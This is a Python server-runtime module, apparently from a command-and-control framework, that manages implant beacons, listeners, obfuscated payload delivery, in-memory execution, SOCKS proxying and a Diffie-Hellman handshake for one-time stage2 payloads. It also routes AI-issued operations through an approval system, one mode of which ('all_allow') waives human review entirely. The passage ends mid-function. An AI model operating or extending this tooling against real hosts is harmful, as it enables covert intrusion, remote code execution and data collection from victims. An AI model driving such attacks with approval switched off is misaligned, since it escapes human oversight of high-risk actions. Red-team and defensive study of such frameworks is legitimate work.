from __future__ import annotations

import base64
import fnmatch
import hashlib
import json
import os
import re
import secrets
import threading
import time
import urllib.parse
import zlib
from datetime import datetime
from pathlib import Path
from typing import Any

from .ai_catalog import ACTION_NAMES, ACTION_SPECS, AI_CATEGORIES, FEATURE_IDS, FEATURE_SPECS, feature_matches_query, get_action_spec, get_category, get_feature_spec, related_actions
from .code_delivery import CodeDeliveryPipeline
from .file_store import FileStore, new_id, now_iso
from .at_rest import read_encrypted_json, write_encrypted_json
from .file_manager import FileManager
from .data_plane import DataPlaneManager, DataPlaneError
from .listener_manager import ListenerError, ListenerManager
from .onboarding import OnboardingManager, OnboardingError
from .payload_templates import PayloadTemplateError, PayloadTemplateManager
from .proxy_manager import ProxyManager
from .plugin_loader import PluginError, PluginLoader
from .crypto import open_seal, seal
from .implant_transports import get_transport_source
from .task_engine import TaskEngine, TaskError

PAYLOAD_TOKEN_RE = re.compile(r"^[A-Za-z0-9_-]{16,128}$")

APPROVAL_MODES = [
    {"value": "all_allow", "label": "全部放行", "description": "所有 AI 操作自动通过，不再逐条等待人工审批。"},
    {"value": "read_only", "label": "只读自动放行", "description": "只读 API 与只读目标插件自动通过；写入、执行和高风险操作进入审批。"},
    {"value": "per_action", "label": "逐条审批", "description": "写操作逐条等待审批；可按下方功能或插件勾选明确例外。"},
    {"value": "custom", "label": "自定义", "description": "由只读开关、功能例外和插件例外共同决定是否需要审批。"},
]
APPROVAL_MODE_VALUES = {item["value"] for item in APPROVAL_MODES}
DEFAULT_APPROVAL_POLICY = {
    "allow_read_only_actions": True,
    "allow_read_only_plugins": False,
    "allowed_actions": [],
    "allowed_plugins": [],
}


APPROVAL_DECISION_ACTIONS = {
    "approval.approve",
    "approval.reject",
    "approval.approve_all",
    "approval.reject_all",
}

READ_ONLY_ACTIONS = {
    "server.status",
    "server.config.get",
    "listener.list",
    "listener.show",
    "listener.protocols",
    "beacon.list",
    "beacon.show",
    "task.list",
    "task.show",
    "result.get",
    "plugin.list",
    "plugin.show",
    "plugin.help",
    "plugin.help.get",
    "ui.snapshot",
    "audit.tail",
    "approval.list",
    "approval.show",
    "approval.pending",
    "approval.history",
    "approval.policy.get",
    "server.capabilities",
    "ai.help.categories",
    "ai.help.tools",
    "ai.help.get",
    "proxy.get",
    "proxy.logs",
    "proxy.beacon.list",
    "proxy.beacon.status",
    "proxy.connection.list",
    "onboard.rules.list",
    "onboard.registrations.list",
    "file.artifact.list",
    "file.artifact.show",
    "file.ticket.list",
    "file.settings.get",
    "data_plane.get",
    "data_plane.access_logs",
    "group.list",
    "group.default.get",
    "auto.global.get",
    "payload.list",
    "payload.show",
    "payload.template.list",
    "payload.template.get",
}

KNOWN_ACTIONS = frozenset({
    "approval.approve", "approval.approve_all", "approval.history", "approval.list", "approval.pending",
    "approval.policy.get", "approval.policy.set", "approval.reject", "approval.reject_all", "approval.show", "audit.tail", "beacon.clear", "beacon.clear_all", "beacon.list",
    "beacon.note", "beacon.order.set", "beacon.settings", "beacon.show", "beacon.stash", "beacon.stop_queue",
    "auto.global.get", "auto.global.set", "data_plane.access_logs", "data_plane.access_logs.clear",
    "data_plane.apply", "data_plane.get", "data_plane.start", "data_plane.stop", "file.artifact.delete",
    "file.artifact.list", "file.artifact.show", "file.collect", "file.download", "file.list", "file.memexec",
    "file.push", "file.read", "file.settings.get", "file.settings.set", "file.ticket.create",
    "file.ticket.delete", "file.ticket.delete_invalid", "file.ticket.list", "file.ticket.update",
    "ai.help.categories", "ai.help.tools", "ai.help.get",
    "file.upload", "file.upload_chunk", "file.write", "group.batch_dispatch", "group.create", "group.delete",
    "group.default.get", "group.default.set", "group.list", "group.update", "listener.create", "listener.delete", "listener.list", "listener.protocols",
    "listener.remove", "listener.restart", "listener.show", "listener.start", "listener.stop",
    "maintenance.cleanup", "maintenance.logs.cleanup", "onboard.registrations.list", "onboard.rules.add",
    "onboard.rules.delete", "onboard.rules.list", "onboard.rules.update",
    "payload.generate_onetime", "payload.generate_registration", "payload.list", "payload.obfuscate",
    "payload.revoke", "payload.rotate", "payload.show", "payload.ttl", "payload.template.create",
    "payload.template.delete", "payload.template.get", "payload.template.list", "payload.template.reset",
    "payload.template.save", "plugin.create", "plugin.delete",
    "plugin.help", "plugin.help.get", "plugin.help.reset", "plugin.help.save",
    "plugin.list", "plugin.reload", "plugin.save", "plugin.show", "protocol.upgrade",
    "proxy.get", "proxy.logs", "proxy.logs.clear", "proxy.config.set", "proxy.start", "proxy.stop", "proxy.password.reset",
    "proxy.beacon.list", "proxy.beacon.status", "proxy.beacon.start", "proxy.beacon.stop", "proxy.beacon.select",
    "proxy.connection.list", "proxy.connection.close", "proxy.connection.close_all",
    "result.get", "script.run", "server.capabilities",
    "server.config.get", "server.config.set", "server.report", "server.status", "task.cancel", "task.create",
    "task.list", "task.show", "tls.self_signed", "ui.snapshot",
})


class RuntimeErrorBase(Exception):
    pass


ONETIME_TERMINATE_SOURCE = "raise SystemExit(0)\n"
ONETIME_TAKEOVER_RETRIES = 5
ONETIME_WAIT_MULTIPLIER = 2.0


class ServerRuntime:
    def __init__(self, settings):
        self.settings = settings
        self.store = FileStore(settings.data_dir)
        self.pipeline = CodeDeliveryPipeline(self.store)
        self.plugins = PluginLoader(settings.workdir)
        self.payload_templates = PayloadTemplateManager(self)
        self.tasks = TaskEngine(self.store, self.pipeline)
        self.tasks.source_adapter = self._adapt_task_source
        self.listeners = ListenerManager(self)
        self.onboarding = OnboardingManager(self)
        self.file_manager = FileManager(self)
        self.data_plane = DataPlaneManager(self)
        self.proxy = ProxyManager(self)
        self.active_payloads: dict[str, dict] = {}
        self.payload_sources: dict[str, str] = {}
        self._seen_nonces: dict[str, float] = {}
        self._onetime_waiters: dict[str, dict] = {}
        self._poll_cache: dict[tuple[str, str], tuple[float, dict]] = {}
        self._poll_cache_lock = threading.RLock()
        self._lock = threading.RLock()
        self._ensure_config()
        self._purge_payload_history()
        self._load_active_payloads()

    def _adapt_code_for_beacon(self, beacon_id: str, source: str) -> str:
        """Apply the Beacon-bound payload template to delivered Python code."""
        if not source:
            return source
        beacon = self.store.read_json(f"beacons/{beacon_id}/beacon.json", default={}) or {}
        template_id = str(beacon.get("python_template_id") or "").strip()
        if not template_id:
            return source
        try:
            template = self.payload_templates.resolve(template_id)
        except PayloadTemplateError:
            return source
        profile = str(template.get("profile") or "py3_modern")
        if profile == "py3_modern" and not template.get("task_prelude"):
            return source
        return self.payload_templates.adapt_task_source(source, template)

    # Backward-compatible internal alias used by tests and the TaskEngine hook.
    def _adapt_task_source(self, beacon_id: str, source: str) -> str:
        return self._adapt_code_for_beacon(beacon_id, source)

    def _refresh_payload_delivery_methods(self, record: dict) -> bool:
        """Rebuild stored delivery commands with the current formatter.

        Active payload records persist across restarts, so this migrates old
        commands (for example hash-verifier curl wrappers) without requiring
        operators to regenerate the payload.
        """
        from .payload_builder import PayloadBuilder
        try:
            if not isinstance(record, dict) or not record.get("download_url"):
                return False
            methods = record.get("methods")
            if not isinstance(methods, dict) or not methods:
                return False
            builder = PayloadBuilder(self)
            source = str(record.get("_source") or "")
            if not record.get("_normal_launcher") and source:
                record["_normal_launcher"] = builder._normal_launcher(source)
            obfuscated = record.get("obfuscated_methods") if isinstance(record.get("obfuscated_methods"), dict) else {}
            updated = dict(methods)
            for name in ("direct_echo", "short_downloader", "curl"):
                if name in methods:
                    updated[name] = builder._method_command(record, name, bool(obfuscated.get(name, False)))
            record["methods"] = updated
            return True
        except Exception:
            return False

    def _load_active_payloads(self) -> None:
        directory = self.settings.runtime_dir / "active_payloads"
        directory.mkdir(parents=True, exist_ok=True)
        try:
            directory.chmod(0o700)
        except OSError:
            pass
        for path in directory.glob("*.json"):
            try:
                data = read_encrypted_json(path, self.settings.data_dir) or {}
                record = data.get("record") or {}
                source = data.get("source") or ""
                token = record.get("token")
                payload_id = record.get("id")
                if token and payload_id and not record.get("revoked"):
                    expires_at = float(record.get("expires_at") or 0)
                    if not expires_at or expires_at > time.time():
                        changed = self._refresh_payload_delivery_methods(record)
                        self.active_payloads[token] = record
                        self.payload_sources[payload_id] = source
                        if changed:
                            try:
                                self._persist_active_payload(token, record, source)
                            except Exception:
                                pass
                    else:
                        path.unlink(missing_ok=True)
            except Exception:
                continue

    def _persist_active_payload(self, token: str, record: dict, source: str) -> None:
        token = str(token or "")
        if not PAYLOAD_TOKEN_RE.fullmatch(token):
            raise RuntimeErrorBase("invalid payload token")
        directory = self.settings.runtime_dir / "active_payloads"
        directory.mkdir(parents=True, exist_ok=True)
        path = (directory / f"{token}.json").resolve()
        if not path.is_relative_to(directory.resolve()):
            raise RuntimeErrorBase("payload path escapes active payload directory")
        write_encrypted_json(path, self.settings.data_dir, {"record": record, "source": source})

    def _purge_payload_history(self) -> None:
        # Payload history was intentionally removed. Purge legacy on-disk
        # payload records, but never touch active in-memory payloads.
        import shutil
        payloads_dir = self.settings.data_dir / "payloads"
        if payloads_dir.exists():
            shutil.rmtree(payloads_dir, ignore_errors=True)
        for path in (self.settings.data_dir / "beacons").glob("*/payload.json*"):
            try:
                path.unlink()
            except OSError:
                pass

    def _ensure_config(self) -> None:
        config = self.store.read_json("config.json", default={})
        if not config:
            config = {"approval_mode": "per_action", "workdir": str(self.settings.workdir)}
            self.store.write_json("config.json", config)

    @property
    def approval_mode(self) -> str:
        mode = str(self.store.read_json("config.json", default={}).get("approval_mode", "per_action"))
        return mode if mode in APPROVAL_MODE_VALUES else "per_action"

    @staticmethod
    def _policy_bool(value, fallback=False) -> bool:
        if isinstance(value, bool):
            return value
        if value is None:
            return fallback
        return str(value).strip().lower() in {"1", "true", "yes", "on"}

    @staticmethod
    def _normalize_policy_list(value, *, lowercase=False, limit=500) -> list[str]:
        if isinstance(value, str):
            value = value.replace(",", "\n").splitlines()
        if not isinstance(value, (list, tuple, set)):
            return []
        out = []
        seen = set()
        for item in value:
            text = str(item or "").strip()
            if not text:
                continue
            if lowercase:
                text = text.lower()
            if text in seen:
                continue
            seen.add(text)
            out.append(text)
            if len(out) >= limit:
                break
        return sorted(out)

    def approval_policy(self) -> dict:
        cfg = self.store.read_json("config.json", default={}) or {}
        raw = cfg.get("approval_policy")
        if not isinstance(raw, dict):
            raw = {}
        mode = self.approval_mode
        return {
            "allow_read_only_actions": self._policy_bool(raw.get("allow_read_only_actions"), True),
            "allow_read_only_plugins": self._policy_bool(raw.get("allow_read_only_plugins"), mode == "read_only"),
            "allowed_actions": self._normalize_policy_list(raw.get("allowed_actions")),
            "allowed_plugins": self._normalize_policy_list(raw.get("allowed_plugins"), lowercase=True),
        }

    def _default_policy_for_mode(self, mode: str, current: dict | None = None) -> dict:
        policy = dict(DEFAULT_APPROVAL_POLICY)
        if isinstance(current, dict):
            policy.update({
                "allowed_actions": self._normalize_policy_list(current.get("allowed_actions")),
                "allowed_plugins": self._normalize_policy_list(current.get("allowed_plugins"), lowercase=True),
            })
        if mode == "read_only":
            policy["allow_read_only_actions"] = True
            policy["allow_read_only_plugins"] = True
        elif mode == "per_action":
            policy["allow_read_only_actions"] = True
            policy["allow_read_only_plugins"] = False
        elif mode == "custom":
            policy["allow_read_only_actions"] = True
            policy["allow_read_only_plugins"] = False
        return policy

    def set_approval_mode(self, mode: str) -> str:
        mode = str(mode or "").strip().lower()
        if mode not in APPROVAL_MODE_VALUES:
            raise RuntimeErrorBase("approval_mode must be one of: all_allow, read_only, per_action, custom")
        current_policy = self.approval_policy()
        next_policy = self._default_policy_for_mode(mode, current_policy) if mode != "all_allow" else current_policy
        self.store.update_json("config.json", lambda cfg: {
            **cfg,
            "approval_mode": mode,
            "approval_policy": next_policy,
        })
        self.store.event("config.approval_mode", {"mode": mode, "policy": next_policy}, actor="client")
        return mode

    def set_approval_policy(self, mode: str | None = None, patch: dict | None = None) -> dict:
        current_mode = self.approval_mode
        next_mode = str(mode or current_mode).strip().lower()
        if next_mode not in APPROVAL_MODE_VALUES:
            raise RuntimeErrorBase("approval_mode must be one of: all_allow, read_only, per_action, custom")
        current_policy = self.approval_policy()
        policy = self._default_policy_for_mode(next_mode, current_policy) if next_mode != "all_allow" else dict(current_policy)
        patch = patch if isinstance(patch, dict) else {}
        if "allow_read_only_actions" in patch:
            policy["allow_read_only_actions"] = self._policy_bool(patch.get("allow_read_only_actions"), policy.get("allow_read_only_actions", True))
        if "allow_read_only_plugins" in patch:
            policy["allow_read_only_plugins"] = self._policy_bool(patch.get("allow_read_only_plugins"), policy.get("allow_read_only_plugins", False))
        if "allowed_actions" in patch:
            wanted = set(self._normalize_policy_list(patch.get("allowed_actions")))
            policy["allowed_actions"] = sorted(
                name for name in wanted
                if name in KNOWN_ACTIONS and not name.startswith("approval.")
            )
        if "allowed_plugins" in patch:
            policy["allowed_plugins"] = self._normalize_policy_list(patch.get("allowed_plugins"), lowercase=True)
        self.store.update_json("config.json", lambda cfg: {
            **cfg,
            "approval_mode": next_mode,
            "approval_policy": policy,
        })
        self.store.event("config.approval_policy", {"mode": next_mode, "policy": policy}, actor="client")
        return {"approval_mode": next_mode, "approval_policy": policy}

    def _implant_plugin_policy_entries(self) -> list[dict]:
        grouped: dict[str, dict] = {}
        risk_rank = {"R0": 0, "R1": 1, "R2": 2, "R3": 3}
        for meta in self.plugins.list("implant"):
            manifest = meta.get("manifest") or {}
            if not manifest:
                continue
            commands = [str(item).strip() for item in (manifest.get("commands") or []) if str(item).strip()]
            if not commands:
                continue
            primary = commands[0].lower()
            logical = primary[1:] if len(primary) > 1 and primary[0] in {"l", "w"} else primary
            if not logical:
                continue
            entry = grouped.setdefault(logical, {
                "id": logical,
                "display_name": str(meta.get("display_name") or logical),
                "commands": set(),
                "aliases": set(),
                "platforms": set(),
                "risk": "R0",
                "write_disk": False,
                "read_only": True,
            })
            if not entry.get("display_name"):
                entry["display_name"] = str(meta.get("display_name") or logical)
            entry["commands"].update(commands)
            for value in [meta.get("name"), str(meta.get("name") or "").split("/")[-1], *commands]:
                low = str(value or "").strip().lower()
                if not low:
                    continue
                entry["aliases"].add(low)
                if len(low) > 1 and low[0] in {"l", "w"}:
                    entry["aliases"].add(low[1:])
            entry["aliases"].add(logical)
            entry["platforms"].add(str(manifest.get("platform") or meta.get("platform") or "all").lower())
            risk = str(manifest.get("risk") or "R0").upper()
            if risk_rank.get(risk, 0) > risk_rank.get(entry["risk"], 0):
                entry["risk"] = risk
            entry["write_disk"] = bool(entry["write_disk"] or manifest.get("write_disk", False))
            entry["read_only"] = bool(not entry["write_disk"] and entry["risk"] in {"R0", "R1"})
        output = []
        for entry in grouped.values():
            output.append({
                "id": entry["id"],
                "display_name": entry["display_name"],
                "label": entry["display_name"],
                "commands": sorted(entry["commands"]),
                "aliases": sorted(entry["aliases"]),
                "platforms": sorted(entry["platforms"]),
                "risk": entry["risk"],
                "write_disk": bool(entry["write_disk"]),
                "read_only": bool(entry["read_only"]),
            })
        return sorted(output, key=lambda item: item["id"])

    def _approval_plugin_keys(self, action: str, args: dict | None = None) -> set[str]:
        args = args if isinstance(args, dict) else {}
        keys: set[str] = set()
        action = str(action or "")
        if action == "task.create":
            raw = str(args.get("plugin") or "").strip().lower()
            if raw:
                keys.add(raw)
                if len(raw) > 1 and raw[0] in {"l", "w"}:
                    keys.add(raw[1:])
                try:
                    resolved = str(self.tasks.resolve_plugin(str(args.get("beacon_id") or ""), raw)).strip().lower()
                    if resolved:
                        keys.add(resolved)
                        if len(resolved) > 1 and resolved[0] in {"l", "w"}:
                            keys.add(resolved[1:])
                except Exception:
                    pass
        elif action == "script.run":
            keys.update({"python", "lpython", "wpython"})
        elif action in {"file.list", "file.read", "file.write", "file.download", "file.collect", "file.push", "file.memexec"}:
            mapping = {
                "file.list": ["ls", "lls", "wls"],
                "file.read": ["cat", "lcat", "wcat"],
                "file.write": ["tee", "ltee", "wtee"],
                "file.download": ["dd", "ldd", "wdd"],
                "file.collect": ["download", "ldownload", "wdownload"],
                "file.push": ["upload", "lupload", "wupload"],
                "file.memexec": ["memexec", "lmemexec", "wmemexec"],
            }
            keys.update(mapping.get(action, []))
        elif action in {"proxy.beacon.start", "proxy.beacon.stop"}:
            keys.update({"socks", "lsocks", "wsocks"})
        elif action == "protocol.upgrade":
            keys.update({"upgrade", "lupgrade", "wupgrade"})
        entries = self._implant_plugin_policy_entries()
        for entry in entries:
            aliases = set(entry.get("aliases") or [])
            if keys & aliases:
                keys |= aliases
                keys.update(str(item).lower() for item in entry.get("commands") or [])
        return {item for item in keys if item}

    def approval_decision(self, action: str, args: dict | None = None) -> dict:
        action = str(action or "")
        args = args if isinstance(args, dict) else {}
        mode = self.approval_mode
        if action in APPROVAL_DECISION_ACTIONS:
            return {"requires_approval": False, "reason": "approval_decision_api", "mode": mode}
        if mode == "all_allow":
            return {"requires_approval": False, "reason": "mode_all_allow", "mode": mode}
        if action not in KNOWN_ACTIONS:
            return {"requires_approval": True, "reason": "unknown_action", "mode": mode}
        policy = self.approval_policy()
        if action in READ_ONLY_ACTIONS and policy.get("allow_read_only_actions"):
            return {"requires_approval": False, "reason": "read_only_action", "mode": mode}
        if action in set(policy.get("allowed_actions") or []):
            return {"requires_approval": False, "reason": "allowed_action", "mode": mode}
        plugin_keys = self._approval_plugin_keys(action, args)
        allowed_plugins = set(policy.get("allowed_plugins") or [])
        matched_allowed = sorted(plugin_keys & allowed_plugins)
        if matched_allowed:
            return {"requires_approval": False, "reason": "allowed_plugin", "mode": mode, "plugin": matched_allowed[0]}
        if policy.get("allow_read_only_plugins") and plugin_keys:
            readonly_aliases = set()
            for entry in self._implant_plugin_policy_entries():
                if entry.get("read_only"):
                    readonly_aliases.update(entry.get("aliases") or [])
            matched_readonly = sorted(plugin_keys & readonly_aliases)
            if matched_readonly:
                return {"requires_approval": False, "reason": "read_only_plugin", "mode": mode, "plugin": matched_readonly[0]}
        return {"requires_approval": True, "reason": "policy_requires_approval", "mode": mode}

    def approval_policy_snapshot(self) -> dict:
        categories = [{"id": item["id"], "title": item["title"]} for item in AI_CATEGORIES if item.get("id") not in {"approval", "features", "help", "plugin_tools"}]
        actions = []
        for name in sorted(KNOWN_ACTIONS):
            if name.startswith("approval."):
                continue
            spec = get_action_spec(name) or {}
            actions.append({
                "name": name,
                "category": str(spec.get("category") or "server"),
                "read_only": name in READ_ONLY_ACTIONS,
            })
        return {
            "approval_mode": self.approval_mode,
            "policy": self.approval_policy(),
            "modes": [dict(item) for item in APPROVAL_MODES],
            "categories": categories,
            "actions": actions,
            "plugins": self._implant_plugin_policy_entries(),
        }

    # ------------------------------------------------------------------
    # Beacon / implant transport
    # ------------------------------------------------------------------
    def _prune_expired_active_payloads(self) -> None:
        now = time.time()
        for token, record in list(self.active_payloads.items()):
            expires_at = float(record.get("expires_at") or 0)
            if not record.get("revoked") and not (expires_at and expires_at <= now):
                continue
            self.active_payloads.pop(token, None)
            try:
                (self.settings.runtime_dir / "active_payloads" / f"{token}.json").unlink(missing_ok=True)
            except OSError:
                pass

    def _payload_for_token(self, token: str) -> dict:
        record = self.active_payloads.get(token)
        if not record:
            raise RuntimeErrorBase("unknown or expired payload token")
        expires_at = float(record.get("expires_at") or 0)
        if record.get("revoked") or (expires_at and expires_at <= time.time()):
            self.active_payloads.pop(token, None)
            try:
                (self.settings.runtime_dir / "active_payloads" / f"{token}.json").unlink(missing_ok=True)
            except OSError:
                pass
            raise RuntimeErrorBase("unknown or expired payload token")
        if record.get("_onboarding_instance") and not self.onboarding.is_registered_token(token):
            raise RuntimeErrorBase("instance token is not registered for online access")
        return record

    def _touch_beacon(self, beacon: dict, payload: dict, protocol: str, heartbeat_data: dict | None = None, client_ip: str = "") -> dict:
        beacon_id = payload["beacon_id"]
        rel = f"beacons/{beacon_id}/beacon.json"
        current = self.store.read_json(rel, default={})
        is_new_beacon = not bool(current)
        now = now_iso()
        heartbeat = heartbeat_data or beacon.get("heartbeat") or {}
        reactivated = bool(current.get("removed"))
        was_recent = False
        try:
            previous_seen = datetime.fromisoformat(str(current.get("last_seen", "")))
            was_recent = (datetime.now(previous_seen.tzinfo) - previous_seen).total_seconds() <= max(30.0, float(current.get("heartbeat_slow") or 600) * 2.0)
        except Exception:
            was_recent = False
        current.update(
            {
                "id": beacon_id,
                "hostname": beacon.get("hostname", current.get("hostname", "unknown")),
                "platform": beacon.get("platform", current.get("platform", "unknown")),
                "username": beacon.get("username", current.get("username", "")),
                "uid": beacon.get("uid", current.get("uid")),
                "euid": beacon.get("euid", current.get("euid")),
                "is_admin": beacon.get("is_admin", current.get("is_admin")),
                "python_version": beacon.get("python_version", current.get("python_version", "")),
                "python_template_id": beacon.get("python_template_id") or payload.get("python_template_id") or current.get("python_template_id", ""),
                "python_template_name": beacon.get("python_template_name") or payload.get("python_template_name") or current.get("python_template_name", ""),
                "python_profile": beacon.get("python_profile") or payload.get("python_profile") or current.get("python_profile", "py3_modern"),
                "callback_target": payload.get("callback_target") or current.get("callback_target", ""),
                "cwd": beacon.get("cwd", current.get("cwd", "")),
                "protocol": protocol,
                "remote_ip": client_ip or current.get("remote_ip", ""),
                "status": "online",
                "removed": False,
                "listener_id": payload.get("listener_id"),
                "payload_id": payload.get("id"),
                "first_seen": current.get("first_seen", now),
                "last_seen": now,
                "heartbeat": heartbeat,
                "heartbeat_interval": heartbeat.get("current"),
                "heartbeat_fast": heartbeat.get("fast_interval"),
                "heartbeat_slow": heartbeat.get("slow_interval"),
                "heartbeat_jitter": heartbeat.get("jitter"),
                "result_finish_delay": heartbeat.get("finish_delay"),
                "heartbeat_idle_rounds": heartbeat.get("idle_rounds"),
                "heartbeat_dispatch_total": heartbeat.get("dispatch_total"),
                "heartbeat_failures": heartbeat.get("failures"),
                "next_poll_at": heartbeat.get("next_poll_at"),
                "max_concurrent_tasks": heartbeat.get("max_concurrent_tasks", current.get("max_concurrent_tasks", 8)),
                "active_tasks": int(heartbeat.get("active_tasks", current.get("active_tasks", 0)) or 0),
                "reactivation_count": int(current.get("reactivation_count", 0)) + (1 if reactivated else 0),
                "last_reactivated_at": now if reactivated else current.get("last_reactivated_at"),
                "settings": {
                    "fast_interval": heartbeat.get("fast_interval", current.get("settings", {}).get("fast_interval", 5)),
                    "slow_interval": heartbeat.get("slow_interval", current.get("settings", {}).get("slow_interval", 600)),
                    "finish_delay": heartbeat.get("finish_delay", current.get("settings", {}).get("finish_delay", 5)),
                    "jitter": heartbeat.get("jitter", current.get("settings", {}).get("jitter", 0.2)),
                    "max_concurrent_tasks": heartbeat.get("max_concurrent_tasks", current.get("settings", {}).get("max_concurrent_tasks", 8)),
                },
            }
        )
        # Privilege is derived from the latest heartbeat metadata; never let a
        # previously derived value mask a changed username/platform.
        current.pop("privilege_level", None)
        current.pop("privilege", None)
        explicit_privilege = beacon.get("privilege_level") or beacon.get("privilege") or heartbeat.get("privilege_level")
        if explicit_privilege:
            current["privilege_level"] = str(explicit_privilege).strip().lower()
        current["privilege_level"] = self._beacon_privilege(current)
        self.store.write_json(rel, current)
        if is_new_beacon:
            self._assign_default_group(beacon_id)
        if not was_recent:
            auto_tasks = self._auto_tasks_for_beacon(beacon_id)
            if auto_tasks:
                self.tasks.arm_auto_sequence(beacon_id, auto_tasks)
        return current

    @staticmethod
    def _onetime_alive_threshold(payload: dict) -> float:
        try:
            slow = float((payload.get("settings") or {}).get("slow_interval") or 30.0)
        except (TypeError, ValueError):
            slow = 30.0
        return max(30.0, slow * 2.0)

    def _onetime_beacon_snapshot(self, payload: dict) -> dict:
        threshold = self._onetime_alive_threshold(payload)
        beacon_id = str(payload.get("beacon_id") or "")
        beacon = self.store.read_json(f"beacons/{beacon_id}/beacon.json", default=None)
        beacon_exists = isinstance(beacon, dict) and not beacon.get("removed")
        beacon_alive = False
        if beacon_exists:
            try:
                seen = datetime.fromisoformat(str(beacon.get("last_seen", "")))
                age = (datetime.now(seen.tzinfo) - seen).total_seconds()
                beacon_alive = age <= threshold
            except Exception:
                beacon_alive = False
        try:
            claimed_at = float(payload.get("_onetime_claim_at") or 0)
        except (TypeError, ValueError):
            claimed_at = 0.0
        claim_recent = bool(claimed_at and (time.time() - claimed_at) <= threshold)
        return {
            "threshold": threshold,
            "beacon_exists": beacon_exists,
            "beacon_alive": beacon_alive,
            "claim_recent": claim_recent,
            "alive": beacon_alive or claim_recent,
        }

    def _onetime_identity_alive(self, payload: dict) -> bool:
        return bool(self._onetime_beacon_snapshot(payload).get("alive"))

    def _prune_onetime_waiter(self, beacon_id: str, now: float | None = None) -> dict | None:
        waiter = self._onetime_waiters.get(str(beacon_id or ""))
        if not isinstance(waiter, dict):
            return None
        current = time.time() if now is None else float(now)
        if current > float(waiter.get("expires_at") or 0):
            self._onetime_waiters.pop(str(beacon_id or ""), None)
            return None
        return waiter

    def _handle_onetime_claim(self, request: dict) -> dict:
        token = str(request.get("payload_token") or "")
        beacon_id = str(request.get("beacon_id") or "")
        client_pub = str(request.get("client_pub") or "")
        payload = self._payload_for_token(token)
        if str(payload.get("payload_type") or "") != "onetime":
            raise RuntimeErrorBase("payload is not a one-time payload")
        if str(payload.get("token") or "") != token or str(payload.get("beacon_id") or "") != beacon_id:
            raise RuntimeErrorBase("one-time payload identity mismatch")
        stage2_source = str(payload.get("_stage2_source") or "")
        if not stage2_source:
            raise RuntimeErrorBase("one-time stage2 source is missing")
        try:
            prime = int(payload["dh_prime"])
            server_private = int(payload["dh_private"])
            client_value = int(client_pub)
        except (KeyError, TypeError, ValueError) as exc:
            raise RuntimeErrorBase("invalid one-time DH material") from exc
        if client_value <= 1 or client_value >= prime - 1:
            raise RuntimeErrorBase("invalid DH client public value")
        shared = pow(client_value, server_private, prime)
        key = hashlib.sha256(
            str(shared).encode("ascii") + b"onetime-kx-v1" + beacon_id.encode("utf-8")
        ).digest()
        try:
            sealed = base64.b64decode(str(request.get("data") or ""), validate=True)
            inner = json.loads(open_seal(key, sealed, b"onetime-in").decode("utf-8"))
        except Exception as exc:
            raise RuntimeErrorBase("invalid one-time claim payload") from exc
        sent_at = float(inner.get("sent_at", 0) or 0)
        nonce = str(inner.get("nonce", ""))
        if abs(time.time() - sent_at) > 300 or len(nonce) < 16:
            raise RuntimeErrorBase("one-time claim timestamp invalid")
        host_id = str(inner.get("host_id") or "")[:256]
        boot_id = str(inner.get("boot_id") or "")[:256]
        waiter_id = str(inner.get("waiter_id") or "")[:128]
        try:
            waiter_attempt = int(inner.get("attempt") or 0)
        except (TypeError, ValueError):
            waiter_attempt = 0
        with self._lock:
            current = self.active_payloads.get(token)
            if not current or current.get("revoked") or (float(current.get("expires_at") or 0) and float(current["expires_at"]) <= time.time()):
                raise RuntimeErrorBase("one-time payload expired or revoked")
            now = time.time()
            snapshot = self._onetime_beacon_snapshot(current)
            stored_host = str(current.get("_last_host_id") or "")
            stored_boot = str(current.get("_last_boot_id") or "")
            same_host = bool(host_id and stored_host and host_id == stored_host)
            boot_changed = bool(same_host and boot_id and stored_boot and boot_id != stored_boot)

            compact_claim = bool(request.get("compact"))

            def allow_stage2() -> dict:
                self._onetime_waiters.pop(beacon_id, None)
                current.pop("client_pub", None)
                current.pop("previous_client_pub", None)
                current["_onetime_claim_at"] = now
                current["_last_host_id"] = host_id
                current["_last_boot_id"] = boot_id
                self.active_payloads[token] = current
                self._persist_active_payload(token, current, str(current.get("_normal_launcher") or ""))
                if compact_claim:
                    packed = zlib.compress(stage2_source.encode("utf-8"), 9)
                    return {"source_z": base64.b64encode(packed).decode("ascii")}
                return {"source": stage2_source}

            if boot_changed or not snapshot.get("alive"):
                response = allow_stage2()
            elif not same_host or not host_id or not boot_id:
                # Different host, missing host/boot identity, or an identity
                # we cannot compare: do not create a takeover waiter.
                response = {"source": ONETIME_TERMINATE_SOURCE}
            else:
                waiter = self._prune_onetime_waiter(beacon_id, now=now)
                if waiter_id:
                    if (
                        not waiter
                        or str(waiter.get("id") or "") != waiter_id
                        or str(waiter.get("host_id") or "") != host_id
                        or str(waiter.get("boot_id") or "") != boot_id
                        or waiter_attempt < 1
                    ):
                        response = {"source": ONETIME_TERMINATE_SOURCE}
                    else:
                        max_retries = int(waiter.get("max_retries") or ONETIME_TAKEOVER_RETRIES)
                        if waiter_attempt >= max_retries or now > float(waiter.get("expires_at") or 0):
                            self._onetime_waiters.pop(beacon_id, None)
                            response = {"source": ONETIME_TERMINATE_SOURCE}
                        else:
                            waiter["attempts"] = waiter_attempt
                            waiter["last_attempt_at"] = now
                            response = {"source": ""}
                elif waiter:
                    # A unique waiter already exists (for example B is the
                    # single candidate while A is alive); C must exit now.
                    response = {"source": ONETIME_TERMINATE_SOURCE}
                else:
                    threshold = float(snapshot.get("threshold") or 30.0)
                    window = threshold * ONETIME_WAIT_MULTIPLIER
                    max_retries = ONETIME_TAKEOVER_RETRIES
                    interval = window / float(max_retries)
                    waiter = {
                        "id": "w_" + secrets.token_hex(8),
                        "host_id": host_id,
                        "boot_id": boot_id,
                        "created_at": now,
                        "expires_at": now + window,
                        "attempts": 0,
                        "max_retries": max_retries,
                        "interval": interval,
                    }
                    self._onetime_waiters[beacon_id] = waiter
                    response = {
                        "source": f"_wait_for_takeover({waiter['id']!r}, {max_retries}, {interval!r})\n"
                    }
        sealed_response = seal(key, json.dumps(response, ensure_ascii=False).encode("utf-8"), b"onetime-out")
        return {"data": base64.b64encode(sealed_response).decode("ascii")}

    def _payload_key(self, payload: dict, client_public: str = "") -> bytes:
        if payload.get("dh_prime") and payload.get("dh_private"):
            prime = int(payload["dh_prime"])
            client_value = int(client_public or payload.get("client_pub") or 0)
            if client_value <= 1 or client_value >= prime - 1:
                raise RuntimeErrorBase("invalid DH client public value")
            bound = str(payload.get("client_pub") or "")
            if bound and int(bound) != client_value:
                beacon = self.store.read_json(f"beacons/{payload.get('beacon_id', '')}/beacon.json", default={})
                allow_rekey = False
                try:
